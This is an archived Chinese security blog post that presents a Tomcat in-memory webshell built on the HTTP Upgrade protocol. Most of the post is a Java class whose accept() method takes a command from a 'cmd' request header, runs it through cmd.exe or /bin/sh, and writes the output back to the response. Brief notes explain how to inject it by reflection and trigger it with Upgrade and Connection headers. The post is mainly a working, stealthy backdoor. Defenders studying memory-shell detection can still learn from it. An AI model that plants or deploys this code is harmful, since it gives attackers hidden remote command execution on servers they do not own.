---
title: Tomcat Upgrade Memshell | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/tomcat-upgrade-memshell
published_at: '2022-08-24'
archived_at: '2026-12-29'
category: 99-uncategorized
tags:
- Tomcat
- Java
- shell
summary: 需要加一个Upgrade等于hello的头，并且Connection要为Upgrade。
license: 版权归原作者所有
content_hash: sha256:bf37f64a73b45cc3d390850238e2988ea1aa0dff3833a7e4b7be6678f3b8568d
---

> **原文标题**：Tomcat Upgrade Memshell | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/tomcat-upgrade-memshell>
> **发布日期**：2022-08-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# Tomcat Upgrade Memshell

需要加一个Upgrade等于hello的头，并且Connection要为Upgrade。

Y4er2022年8月24日1 分钟阅读

[#Tomcat](/tags/Tomcat/)[#Java](/tags/Java/)[#shell](/tags/shell/)

```java
package com.example.upgradememshell;

import org.apache.coyote.*;
import org.apache.coyote.http11.upgrade.InternalHttpUpgradeHandler;
import org.apache.tomcat.util.net.SocketWrapperBase;

import java.lang.reflect.Field;
import java.nio.ByteBuffer;

public class MyUpgrade implements UpgradeProtocol {
    @Override
    public String getHttpUpgradeName(boolean b) {
        return null;
    }

    @Override
    public byte[] getAlpnIdentifier() {
        return new byte[0];
    }

    @Override
    public String getAlpnName() {
        return null;
    }

    @Override
    public Processor getProcessor(SocketWrapperBase<?> socketWrapperBase, Adapter adapter) {
        return null;
    }

    @Override
    public InternalHttpUpgradeHandler getInternalUpgradeHandler(Adapter adapter, Request request) {
        return null;
    }

    @Override
    public boolean accept(Request request) {
        String p = request.getHeader("cmd");
        try {
            String[] cmd = System.getProperty("os.name").toLowerCase().contains("win") ? new String[]{"cmd.exe", "/c", p} : new String[]{"/bin/sh", "-c", p};
            Field response = org.apache.coyote.Request.class.getDeclaredField("response");
            response.setAccessible(true);
            Response resp = (Response) response.get(request);
            byte[] result = new java.util.Scanner(new ProcessBuilder(cmd).start().getInputStream()).useDelimiter("\\A").next().getBytes();
            resp.doWrite(ByteBuffer.wrap(result));
        } catch (Exception e) {
        }
        return false;
    }
}
```

直接从request中反射put进去就行

![image.png](./images/01.webp)

需要加一个Upgrade等于hello的头，并且Connection要为Upgrade

![image.png](./images/02.webp)

![image.png](./images/03.webp)

在Processor做的内存马。

参考

1. <https://cloud.tencent.com/developer/article/1181587>
2. <https://tttang.com/archive/1709/>

文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。

[← 上一篇**网鼎杯2022 BadBean Hessian2反序列化**](/posts/wangdingbei-badbean-hessian2/)

[下一篇 →**CVE-2022-22955 VMware Workspace ONE Access OAuth2TokenResourceController Auth Bypass**](/posts/cve-2022-22955-vmware-workspace-one-access-oauth2tokenresourcecontroller-auth-bypass/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年4月15日7 分钟阅读

## [解决哥斯拉内存马pagecontext的问题](/posts/solve-the-problem-of-godzilla-memory-shell-pagecontext/)

前言 注入内存马借助当前的webshell工具而言，冰蝎可以通过创建hashmap放入request、response、session替换pagecontext来解决。

[#Java](/tags/Java/)[#内存马](/tags/%E5%86%85%E5%AD%98%E9%A9%AC/)

[→](/posts/solve-the-problem-of-godzilla-memory-shell-pagecontext/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年4月2日11 分钟阅读

## [Java反序列化注入冰蝎内存马相关踩坑笔记](/posts/java-deserialization-inject-behinder-memshell-note/)

朋友叫帮忙打一个内存马进去，用的是cb链，无cc依赖，我寻思这不是有手就行吗，谁知道接下来遇到了无数的坑。

[#Java](/tags/Java/)[#冰蝎](/tags/%E5%86%B0%E8%9D%8E/)[#内存马](/tags/%E5%86%85%E5%AD%98%E9%A9%AC/)

[→](/posts/java-deserialization-inject-behinder-memshell-note/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2020年9月24日2 分钟阅读

## [Spring Cloud SnakeYAML 一键注册cmd shell和reGeorg](/posts/spring-cloud-snakeyaml-shell-regeorg/)

使用Spring Cloud SnakeYAML的反序列化漏洞一键注册cmd shell和reGeorg。

[#Java](/tags/Java/)[#内存shell](/tags/%E5%86%85%E5%AD%98shell/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)

[→](/posts/spring-cloud-snakeyaml-shell-regeorg/)
